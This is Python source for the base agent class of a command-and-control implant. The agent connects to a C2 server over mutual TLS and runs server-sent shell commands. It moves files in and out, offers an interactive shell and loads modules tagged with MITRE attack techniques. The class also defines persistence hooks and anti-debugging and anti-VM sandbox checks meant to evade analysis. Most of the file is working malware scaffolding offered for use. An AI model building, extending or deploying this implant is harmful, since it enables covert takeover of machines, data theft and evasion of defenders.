"""
Base Agent class for C2 Framework.
Provides secure communication, module loading, persistence, and extensibility.
"""
import abc
import asyncio
import hashlib
import hmac
import json
import os
import platform
import re
import secrets
import shlex
import ssl
import sys
import threading
import time
import uuid
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Dict, List, Optional, Callable, Awaitable
from cryptography.hazmat.primitives.asymmetric import x25519
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.primitives import hashes

from config import CONFIG
from crypto import CRYPTO


@dataclass
class ModuleResult:
    """Resultado padronizado de execução de módulo."""
    module: str
    success: bool
    output: Any = None
    error: Optional[str] = None
    mitre_techniques: List[str] = field(default_factory=list)
    timestamp: float = field(default_factory=time.time)


@dataclass
class AgentConfig:
    """Configuração do agente carregada do servidor."""
    agent_id: int
    server_host: str
    server_port: int
    cert_pem: str
    key_pem: str
    ca_pem: str
    hmac_key: bytes
    session_key: bytes
    modules_enabled: List[str] = field(default_factory=list)
    heartbeat_interval: int = 30
    jitter_percent: int = 20
    key_rotation_interval: int = 3600


class Module(abc.ABC):
    """Classe base para módulos do agente."""

    name: str = "base"
    description: str = "Base module"
    mitre_techniques: List[str] = []
    requires_admin: bool = False
    platform: List[str] = ["linux", "windows"]  # ou ["linux"], ["windows"]

    @abc.abstractmethod
    async def run(self, agent: "BaseAgent", params: Dict[str, Any] = None) -> ModuleResult:
        """Executa o módulo."""
        pass

    def validate_platform(self) -> bool:
        current = platform.system().lower()
        return current in [p.lower() for p in self.platform]


class BaseAgent(abc.ABC):
    """Agente base com comunicação segura, módulos, persistência."""

    def __init__(self, config: AgentConfig):
        self.config = config
        self.agent_id = config.agent_id
        self.running = False
        self.connected = False
        self.reader: Optional[asyncio.StreamReader] = None
        self.writer: Optional[asyncio.StreamWriter] = None
        self.ssl_context: Optional[ssl.SSLContext] = None
        self.modules: Dict[str, Module] = {}
        self.module_results: List[ModuleResult] = []
        self._heartbeat_task: Optional[asyncio.Task] = None
        self._key_rotation_task: Optional[asyncio.Task] = None
        self._command_queue: asyncio.Queue = asyncio.Queue()
        self._response_queue: asyncio.Queue = asyncio.Queue()
        self._last_heartbeat = 0
        self._commands_processed = 0
        self._ecdh_private: Optional[x25519.X25519PrivateKey] = None
        self._ecdh_public: Optional[x25519.X25519PublicKey] = None
        self._peer_public_key: Optional[x25519.X25519PublicKey] = None
        self._send_seq = 0
        self._recv_seq = 0
        self._seen_sequences: set = set()  # For replay protection

    # ==================== CONNECTION MANAGEMENT ====================

    async def connect(self) -> bool:
        """Estabelece conexão TLS mútua com o servidor C2."""
        try:
            self._setup_ssl_context()

            self.reader, self.writer = await asyncio.open_connection(
                self.config.server_host,
                self.config.server_port,
                ssl=self.ssl_context,
                server_hostname=self.config.server_host,
            )

            # Verifica certificado do servidor
            await self._verify_server_cert()

            # Handshake + ECDH key exchange
            await self._perform_handshake()

            self.connected = True
            self._start_time = time.time()
            self._start_background_tasks()
            return True

        except Exception as e:
            await self._log("error", f"Connection failed: {e}")
            return False

    def _setup_ssl_context(self):
        """Configura contexto SSL com mTLS."""
        self.ssl_context = ssl.create_default_context(ssl.Purpose.SERVER_AUTH)

        # Load agent certificate and key for mutual TLS
        cert_pem = self.config.cert_pem
        key_pem = self.config.key_pem
        if cert_pem and key_pem:
            import tempfile
            with tempfile.NamedTemporaryFile(mode='w', suffix='.pem', delete=False) as cert_f:
                cert_f.write(cert_pem)
                cert_path = cert_f.name
            with tempfile.NamedTemporaryFile(mode='w', suffix='.key', delete=False) as key_f:
                key_f.write(key_pem)
                key_path = key_f.name
            try:
                self.ssl_context.load_cert_chain(certfile=cert_path, keyfile=key_path)
            finally:
                os.unlink(cert_path)
                os.unlink(key_path)

        self.ssl_context.load_verify_locations(cadata=self.config.ca_pem)
        self.ssl_context.verify_mode = ssl.CERT_REQUIRED
        self.ssl_context.minimum_version = ssl.TLSVersion.TLSv1_3
        self.ssl_context.set_ciphers('ECDHE+AESGCM:ECDHE+CHACHA20')

    async def _verify_server_cert(self):
        """Verifica certificado do servidor (pinning via fingerprint SHA256)."""
        if self.writer and self.writer.get_extra_info('ssl_object'):
            ssl_obj = self.writer.get_extra_info('ssl_object')
            cert_der = ssl_obj.getpeercert(binary_form=True)
            if cert_der:
                # Calculate SHA256 fingerprint
                fingerprint = hashlib.sha256(cert_der).hexdigest()
                # Compare with expected fingerprint from config (direct equality for public fingerprint)
                expected_fingerprint = getattr(self.config, 'server_cert_fingerprint', None)
                if expected_fingerprint:
                    # Normalize both to lowercase for case-insensitive comparison
                    # Direct equality is correct for public fingerprints; hmac.compare_digest
                    # is for timing-safe comparison of secrets, not needed here.
                    if fingerprint.lower() != expected_fingerprint.lower():
                        await self._log("error", f"Certificate pinning failed: expected {expected_fingerprint}, got {fingerprint}")
                        raise ssl.SSLError("Certificate fingerprint mismatch - possible MITM")
                    await self._log("info", "Server certificate pinning verified")
                else:
                    await self._log("warning", "No server certificate fingerprint configured - skipping pinning")

    async def _perform_handshake(self):
        """Handshake seguro com ECDH key exchange."""
        # Gera par ECDH
        self._ecdh_private, self._ecdh_public = CRYPTO.generate_ecdh_keypair()

        # Envia handshake
        handshake = {
            "type": "handshake",
            "agent_id": self.agent_id,
            "platform": platform.system().lower(),
            "hostname": platform.node(),
            "username": os.getlogin() if hasattr(os, 'getlogin') else os.environ.get('USER', 'unknown'),
            "version": "2.0.0",
            "ecdh_public": self._ecdh_public.public_bytes_raw().hex(),
            "capabilities": self._get_capabilities(),
        }
        await self._send_secure(handshake)

        # Aguarda resposta com chave pública do servidor
        response = await self._recv_secure()
        if response and response.get("type") == "handshake_ack":
            peer_hex = response.get("ecdh_public")
            if peer_hex:
                self._peer_public_key = x25519.X25519PublicKey.from_public_bytes(bytes.fromhex(peer_hex))
                # Deriva chave de sessão compartilhada
                shared = CRYPTO.derive_shared_key(self._ecdh_private, self._peer_public_key)
                CRYPTO._session_keys[self.agent_id] = shared
                await self._log("info", "ECDH key exchange completed")

    def _get_capabilities(self) -> Dict[str, Any]:
        """Retorna capacidades do agente."""
        return {
            "modules": list(self.modules.keys()),
            "platform": platform.system().lower(),
            "arch": platform.machine(),
            "python_version": sys.version.split()[0],
            "admin": self._is_admin(),
        }

    # ==================== SECURE COMMUNICATION ====================

    async def _send_secure(self, message: Dict[str, Any]):
        """Envia mensagem com HMAC + criptografia AES-GCM + sequence number."""
        payload = json.dumps(message, separators=(',', ':')).encode()
        nonce, ciphertext, tag = CRYPTO.encrypt(self.agent_id, payload)

        # Increment and include sequence number for replay protection
        self._send_seq += 1
        seq = self._send_seq

        envelope = {
            "v": 2,  # protocolo version
            "aid": self.agent_id,
            "ts": time.time(),
            "seq": seq,
            "nonce": nonce.hex(),
            "ct": ciphertext.hex(),
            "tag": tag.hex(),
            "hmac": CRYPTO.sign_message(self.agent_id, payload, seq),
        }
        data = json.dumps(envelope, separators=(',', ':')).encode() + b'\n'
        self.writer.write(data)
        await self.writer.drain()

    async def _recv_secure(self) -> Optional[Dict[str, Any]]:
        """Recebe e valida mensagem segura com replay protection."""
        try:
            # Add timeout to prevent indefinite blocking
            line = await asyncio.wait_for(self.reader.readline(), timeout=30.0)
            if not line:
                return None

            envelope = json.loads(line.decode())
            payload = bytes.fromhex(envelope["ct"])
            nonce = bytes.fromhex(envelope["nonce"])
            tag = bytes.fromhex(envelope["tag"])
            hmac_sig = envelope["hmac"]
            seq = envelope.get("seq", 0)

            # Replay protection: reject duplicate sequence numbers
            if seq in self._seen_sequences:
                await self._log("warning", f"Replay attack detected: duplicate seq {seq}")
                return None
            self._seen_sequences.add(seq)
            # Keep set bounded
            if len(self._seen_sequences) > 10000:
                # Remove oldest half
                self._seen_sequences = set(sorted(self._seen_sequences)[5000:])

            # Verifica HMAC com sequence number
            if not CRYPTO.verify_message(self.agent_id, payload, hmac_sig, seq):
                await self._log("warning", "HMAC verification failed")
                return None

            # Descriptografa
            plaintext = CRYPTO.decrypt(self.agent_id, nonce, payload, tag)
            return json.loads(plaintext.decode())

        except Exception as e:
            await self._log("error", f"Secure recv failed: {e}")
            return None

    # ==================== HEARTBEAT & KEY ROTATION ====================

    def _start_background_tasks(self):
        """Inicia tasks de background."""
        self._heartbeat_task = asyncio.create_task(self._heartbeat_loop())
        self._key_rotation_task = asyncio.create_task(self._key_rotation_loop())

    async def _heartbeat_loop(self):
        """Loop de heartbeat com jitter."""
        while self.running:
            interval = self.config.heartbeat_interval
            jitter = interval * self.config.jitter_percent / 100
            wait = interval + secrets.randbelow(int(jitter * 2)) - int(jitter)

            await asyncio.sleep(wait)

            if not self.connected:
                await self._reconnect()
                continue

            heartbeat = {
                "type": "heartbeat",
                "agent_id": self.agent_id,
                "timestamp": time.time(),
                "uptime": time.time() - self._start_time,
                "commands_processed": self._commands_processed,
                "status": "alive",
            }
            await self._send_secure(heartbeat)
            self._last_heartbeat = time.time()

    async def _key_rotation_loop(self):
        """Rotaciona chaves de sessão periodicamente."""
        while self.running:
            await asyncio.sleep(self.config.key_rotation_interval)
            if not self.connected:
                continue

            # Novo ECDH key exchange
            self._ecdh_private, self._ecdh_public = CRYPTO.generate_ecdh_keypair()
            rotation_msg = {
                "type": "key_rotation",
                "agent_id": self.agent_id,
                "ecdh_public": self._ecdh_public.public_bytes_raw().hex(),
            }
            await self._send_secure(rotation_msg)

            # Aguarda nova chave do servidor
            response = await self._recv_secure()
            if response and response.get("type") == "key_rotation_ack":
                peer_hex = response.get("ecdh_public")
                if peer_hex:
                    self._peer_public_key = x25519.X25519PublicKey.from_public_bytes(bytes.fromhex(peer_hex))
                    shared = CRYPTO.derive_shared_key(self._ecdh_private, self._peer_public_key)
                    CRYPTO._session_keys[self.agent_id] = shared
                    await self._log("info", "Key rotation completed")

    # ==================== MODULE SYSTEM ====================

    def register_module(self, module: Module):
        """Registra um módulo."""
        if module.validate_platform():
            self.modules[module.name] = module
            # Schedule log - create task if event loop running
            try:
                asyncio.create_task(self._log("info", f"Module loaded: {module.name}"))
            except RuntimeError:
                # No event loop running yet, log directly
                print(json.dumps({
                    "timestamp": time.time(),
                    "level": "info",
                    "agent_id": self.agent_id,
                    "message": f"Module loaded: {module.name}",
                }, separators=(',', ':')))

    def unregister_module(self, name: str):
        """Remove um módulo."""
        if name in self.modules:
            del self.modules[name]

    async def execute_module(self, name: str, params: Dict[str, Any] = None) -> ModuleResult:
        """Executa um módulo registrado."""
        if name not in self.modules:
            return ModuleResult(module=name, success=False, error="Module not found")

        module = self.modules[name]
        if module.requires_admin and not self._is_admin():
            return ModuleResult(module=name, success=False, error="Admin required")

        try:
            result = await module.run(self, params or {})
            self.module_results.append(result)
            return result
        except Exception as e:
            return ModuleResult(module=name, success=False, error=str(e))

    # ==================== COMMAND PROCESSING ====================

    async def process_commands(self):
        """Loop principal de processamento de comandos."""
        self.running = True
        self._start_time = time.time()

        while self.running:
            try:
                message = await self._recv_secure()
                if not message:
                    await self._reconnect()
                    continue

                msg_type = message.get("type")

                if msg_type == "command":
                    await self._handle_command(message)
                elif msg_type == "module_load":
                    await self._handle_module_load(message)
                elif msg_type == "module_unload":
                    await self._handle_module_unload(message)
                elif msg_type == "config_update":
                    await self._handle_config_update(message)
                elif msg_type == "key_rotation_ack":
                    await self._handle_key_rotation_ack(message)
                elif msg_type == "disconnect":
                    break

            except asyncio.CancelledError:
                break
            except Exception as e:
                await self._log("error", f"Command processing error: {e}")
                await asyncio.sleep(5)

    async def _handle_command(self, message: Dict[str, Any]):
        """Processa comando do servidor."""
        self._commands_processed += 1
        action = message.get("action")
        payload = message.get("payload", {})
        cmd_id = message.get("cmd_id")

        try:
            if action == "exec":
                result = await self._exec_command(payload.get("cmd", ""), payload.get("shell", True))
            elif action == "module":
                result = await self.execute_module(payload.get("module"), payload.get("params"))
                result = {"module": result.module, "success": result.success, "output": result.output, "error": result.error}
            elif action == "download":
                result = await self._download_file(payload.get("path"))
            elif action == "upload":
                result = await self._upload_file(payload.get("path"), payload.get("data"))
            elif action == "shell":
                result = await self._interactive_shell(payload.get("cmd"))
            else:
                result = {"error": f"Unknown action: {action}"}

        except Exception as e:
            result = {"error": str(e)}

        response = {
            "type": "response",
            "cmd_id": cmd_id,
            "agent_id": self.agent_id,
            "result": result,
            "timestamp": time.time(),
        }
        await self._send_secure(response)

    # Command allowlist for security - only these commands can be executed
    COMMAND_ALLOWLIST = [
        r'^ls\s', r'^pwd$', r'^whoami$', r'^id$', r'^uname\s', r'^cat\s',
        r'^head\s', r'^tail\s', r'^grep\s', r'^find\s', r'^ps\s', r'^netstat\s',
        r'^ss\s', r'^ip\s', r'^ifconfig\s', r'^route\s', r'^arp\s', r'^df\s',
        r'^du\s', r'^free\s', r'^uptime$', r'^w\s', r'^who\s', r'^last\s',
        r'^history\s', r'^env\s', r'^printenv\s', r'^which\s', r'^whereis\s',
        r'^systemctl\s', r'^service\s', r'^journalctl\s', r'^dmesg\s',
        r'^lsof\s', r'^netstat\s', r'^ss\s', r'^iptables\s', r'^firewall-cmd\s',
    ]

    # Dangerous shell metacharacters that allow chaining or substitution
    # outside the validated command. If any of these appear in the raw
    # command string, reject it outright — splitting on ;|& alone is not
    # enough because $(...) and backticks execute in the same shell.
    DANGEROUS_SHELL_CHARS = ['$', '`', '\n', '\r']

    def _validate_command(self, cmd: str) -> bool:
        """Valida comando contra allowlist de comandos permitidos.

        Rejects the full raw string if it contains shell metacharacters
        that could smuggle an unlisted command past the per-part check.
        """
        cmd = cmd.strip()
        if not cmd:
            return False

        # Reject any shell substitution / command execution characters
        for ch in self.DANGEROUS_SHELL_CHARS:
            if ch in cmd:
                return False

        # Split by command separators
        parts = re.split(r'[;&|]', cmd)
        for part in parts:
            part = part.strip()
            if not part:
                continue
            # Check against allowlist
            allowed = False
            for pattern in self.COMMAND_ALLOWLIST:
                if re.match(pattern, part):
                    allowed = True
                    break
            if not allowed:
                return False
        return True

    async def _exec_command(self, cmd: str, shell: bool = True) -> Dict[str, Any]:
        """Executa comando no sistema com validação de segurança."""
        # Validate command against allowlist
        if not self._validate_command(cmd):
            return {
                "stdout": "",
                "stderr": f"Command not allowed: {cmd[:100]}",
                "exit_code": -1,
            }

        try:
            if shell:
                # Use shlex.split for safer parsing
                proc = await asyncio.create_subprocess_shell(
                    cmd,
                    stdout=asyncio.subprocess.PIPE,
                    stderr=asyncio.subprocess.PIPE,
                )
            else:
                args = shlex.split(cmd)
                proc = await asyncio.create_subprocess_exec(
                    *args,
                    stdout=asyncio.subprocess.PIPE,
                    stderr=asyncio.subprocess.PIPE,
                )
            stdout, stderr = await proc.communicate()
            return {
                "stdout": stdout.decode(errors='ignore'),
                "stderr": stderr.decode(errors='ignore'),
                "exit_code": proc.returncode,
            }
        except Exception as e:
            return {"error": str(e)}

    # ==================== PERSISTENCE (ABSTRACT) ====================

    @abc.abstractmethod
    async def install_persistence(self, method: str = None) -> bool:
        """Instala persistência no sistema."""
        pass

    @abc.abstractmethod
    async def remove_persistence(self) -> bool:
        """Remove persistência."""
        pass

    @abc.abstractmethod
    async def check_persistence(self) -> bool:
        """Verifica se persistência está ativa."""
        pass

    # ==================== ANTI-ANALYSIS ====================

    def _is_admin(self) -> bool:
        """Verifica se roda com privilégios elevados."""
        try:
            return os.geteuid() == 0
        except AttributeError:
            import ctypes
            return ctypes.windll.shell32.IsUserAnAdmin() != 0

    async def _anti_debug_check(self) -> bool:
        """Verifica se está sendo debugado. Retorna True se debugado."""
        system = platform.system().lower()
        try:
            if system == "linux":
                # Check /proc/self/status for TracerPid
                with open("/proc/self/status", "r") as f:
                    for line in f:
                        if line.startswith("TracerPid:"):
                            tracer_pid = int(line.split(":")[1].strip())
                            return tracer_pid != 0
            elif system == "windows":
                import ctypes
                # IsDebuggerPresent
                if ctypes.windll.kernel32.IsDebuggerPresent():
                    return True
                # CheckRemoteDebuggerPresent
                h_process = ctypes.windll.kernel32.GetCurrentProcess()
                debugger_present = ctypes.c_bool(False)
                ctypes.windll.kernel32.CheckRemoteDebuggerPresent(h_process, ctypes.byref(debugger_present))
                if debugger_present.value:
                    return True
        except Exception:
            pass
        return False

    async def _anti_vm_check(self) -> bool:
        """Verifica se está em VM/Sandbox. Retorna True se VM detectada."""
        system = platform.system().lower()
        vm_indicators = []

        try:
            if system == "linux":
                # Check MAC addresses (VMware, VirtualBox, Hyper-V, QEMU)
                vm_macs = [
                    "00:05:69", "00:0c:29", "00:1c:14", "00:50:56",  # VMware
                    "08:00:27", "0a:00:27",  # VirtualBox
                    "00:15:5d", "00:1d:d8",  # Hyper-V
                    "52:54:00",  # QEMU/KVM
                    "00:16:3e",  # Xen
                ]
                try:
                    with open("/sys/class/net/eth0/address", "r") as f:
                        mac = f.read().strip().lower()
                        for vm_mac in vm_macs:
                            if mac.startswith(vm_mac.lower()):
                                vm_indicators.append(f"VM MAC detected: {mac}")
                except Exception:
                    pass

                # Check CPU count (VMs often have 1-2 CPUs)
                try:
                    with open("/proc/cpuinfo", "r") as f:
                        cpu_count = sum(1 for line in f if line.startswith("processor"))
                        if cpu_count <= 1:
                            vm_indicators.append(f"Low CPU count: {cpu_count}")
                except Exception:
                    pass

                # Check disk size (small disks indicate VM)
                try:
                    import shutil
                    total, _, _ = shutil.disk_usage("/")
                    if total < 20 * 1024**3:  # < 20GB
                        vm_indicators.append(f"Small disk: {total // 1024**3}GB")
                except Exception:
                    pass

                # Check for VM processes
                vm_processes = [
                    "vmtoolsd", "vmware", "vboxservice", "vboxtray",
                    "qemu-ga", "virtio", "xenbus", "hyperv"
                ]
                try:
                    import psutil
                    for proc in psutil.process_iter(['name']):
                        if any(vm in proc.info['name'].lower() for vm in vm_processes):
                            vm_indicators.append(f"VM process: {proc.info['name']}")
                except Exception:
                    pass

                # Timing check (VMs often have inconsistent timing)
                start = time.perf_counter()
                time.sleep(0.01)
                elapsed = time.perf_counter() - start
                if elapsed > 0.05:  # > 50ms for 10ms sleep indicates VM
                    vm_indicators.append(f"Timing anomaly: {elapsed*1000:.1f}ms")

            elif system == "windows":
                import ctypes
                import wmi
                # Check BIOS/Manufacturer via WMI
                try:
                    c = wmi.WMI()
                    for bios in c.Win32_BIOS():
                        if any(vm in bios.Manufacturer.lower() for vm in ["vmware", "virtualbox", "qemu", "xen", "innotek"]):
                            vm_indicators.append(f"VM BIOS: {bios.Manufacturer}")
                    for comp in c.Win32_ComputerSystem():
                        if any(vm in comp.Model.lower() for vm in ["vmware", "virtualbox", "vm", "qemu", "xen"]):
                            vm_indicators.append(f"VM Model: {comp.Model}")
                        if comp.NumberOfProcessors <= 1:
                            vm_indicators.append(f"Low CPU count: {comp.NumberOfProcessors}")
                except Exception:
                    pass

        except Exception as e:
            await self._log("debug", f"Anti-VM check error: {e}")

        if vm_indicators:
            await self._log("warning", f"VM/Sandbox indicators: {', '.join(vm_indicators)}")
            return True
        return False

    # ==================== UTILITIES ====================

    async def _log(self, level: str, message: str):
        """Log estruturado em JSON."""
        log_entry = {
            "timestamp": time.time(),
            "level": level,
            "agent_id": self.agent_id,
            "message": message,
        }
        # Structured JSON logging
        print(json.dumps(log_entry, separators=(',', ':')))

    async def _reconnect(self):
        """Tenta reconectar com backoff exponencial."""
        self.connected = False
        backoff = 5
        max_backoff = 300

        while self.running:
            await self._log("info", f"Reconnecting in {backoff}s...")
            await asyncio.sleep(backoff)
            if await self.connect():
                return
            backoff = min(backoff * 2, max_backoff)

    async def shutdown(self):
        """Desligamento limpo."""
        self.running = False
        if self._heartbeat_task:
            self._heartbeat_task.cancel()
            try:
                await self._heartbeat_task
            except asyncio.CancelledError:
                pass
        if self._key_rotation_task:
            self._key_rotation_task.cancel()
            try:
                await self._key_rotation_task
            except asyncio.CancelledError:
                pass
        if self.writer:
            self.writer.close()
            await self.writer.wait_closed()
        await self._log("info", "Agent shutdown complete")


